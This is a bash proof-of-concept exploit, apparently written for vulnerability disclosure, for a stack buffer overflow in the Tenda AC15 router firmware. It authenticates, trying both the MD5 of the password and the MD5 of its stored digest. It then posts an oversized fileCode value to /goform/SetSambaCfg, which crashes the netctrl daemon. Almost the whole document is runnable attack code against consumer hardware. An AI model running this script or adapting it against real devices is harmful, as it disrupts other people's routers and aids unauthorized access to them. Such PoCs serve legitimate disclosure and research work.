#!/bin/bash
# PoC for [CVE-TBD] Tenda AC15 V15.03.05.20 Stack-based Buffer Overflow (CWE-787).
#
# /goform/SetSambaCfg stores the fileCode parameter without validation as usb.ftp.charset, and
# netctrl copies that value into a 128-byte stack buffer when it (re)starts the FTP service,
# which the same form requests with "cfm post netctrl 51?op=5". The value survives the request,
# so the overflow happens in the other process, when it reads the stored configuration.
#
# Sequence: login -> (USB volume must be mounted) -> store 600-byte fileCode -> the form itself
# asks netctrl to start the FTP service -> netctrl copies the value and terminates.
#
# Lab device only: the daemon is restarted by cfmd, so upload the settings page again to repeat
# the crash. Nothing else on the device is changed.
#
# Usage: poc.sh <router> [port] [admin-password] [cookie]
#   admin-password  administrator password in clear text (factory: empty)
#   cookie          optional, an already authenticated "password=..." cookie; when given, the
#                   login step is skipped
# Requires: bash, curl, md5sum.
set -u
HOST=${1:?usage: poc.sh <router> [port] [admin-password] [cookie]}
PORT=${2:-80}
PASS=${3:-}
COOKIE=${4:-}
BASE="http://$HOST:$PORT"
JAR=$(mktemp)
HDR=$(mktemp)
trap 'rm -f "$JAR" "$HDR"' EXIT

md5() { printf '%s' "$1" | md5sum | cut -d' ' -f1; }
# the device compares the submitted password against the stored value and also accepts the MD5
# of the stored value, so try both forms
try_login() {
    curl -s -o /tmp/.poc_login -D "$HDR" -m 15 -c "$JAR" -b "$JAR" \
        --data "username=admin&password=$1" "$BASE/login/Auth" || return 1
    grep -qi 'Set-Cookie: *password=' "$HDR" && grep -qi 'Location: http://' "$HDR" && \
        ! grep -qi 'login/Auth$' "$HDR"
}

echo "[*] target $BASE"
CKARG=""
if [ -n "$COOKIE" ]; then
    CKARG="$COOKIE"
    echo "[*] using the supplied session cookie"
else
    echo "[*] login"
    # prime the session, then try the two accepted forms of the password
    curl -s -o /dev/null -m 15 -c "$JAR" -b "$JAR" "$BASE/main.html" || true
    if try_login "$(md5 "$PASS")"; then
        echo "    accepted (md5 form)"
    elif try_login "$(md5 "$(md5 "$PASS")")"; then
        echo "    accepted (md5 of stored digest)"
    else
        echo "[-] login failed; pass a session cookie as the 4th argument"
        exit 1
    fi
    CKARG=$(grep -i 'Set-Cookie' "$HDR" | tr -d '\r' | sed 's/^[Ss]et-[Cc]ookie: *//' | cut -d';' -f1 | head -1)
fi

# 600 bytes reaches the 128-byte buffer in netctrl with a wide margin
PAYLOAD=$(printf 'A%.0s' $(seq 1 600))
echo "[*] storing usb.ftp.charset with a ${#PAYLOAD}-byte value"
code=$(curl -s -o /dev/null -w '%{http_code}' -H "Cookie: $CKARG" \
    --data-urlencode "fileCode=$PAYLOAD" \
    --data "password=admin&premitEn=0&internetPort=21&action=modify&usbName=usb1&guestuser=guest&guestpwd=guest&guestaccess=rw" \
    "$BASE/goform/SetSambaCfg")
echo "    POST /goform/SetSambaCfg -> $code"
if [ "$code" != "200" ]; then
    echo "[-] the form was not accepted (not authenticated?)"
    exit 1
fi

echo "[*] the handler has posted netctrl op=5, so netctrl copies the value when it starts the"
echo "    FTP service. On the device the USB/FTP settings page stops loading while cfmd keeps"
echo "    restarting netctrl; submitting this form again repeats the crash."
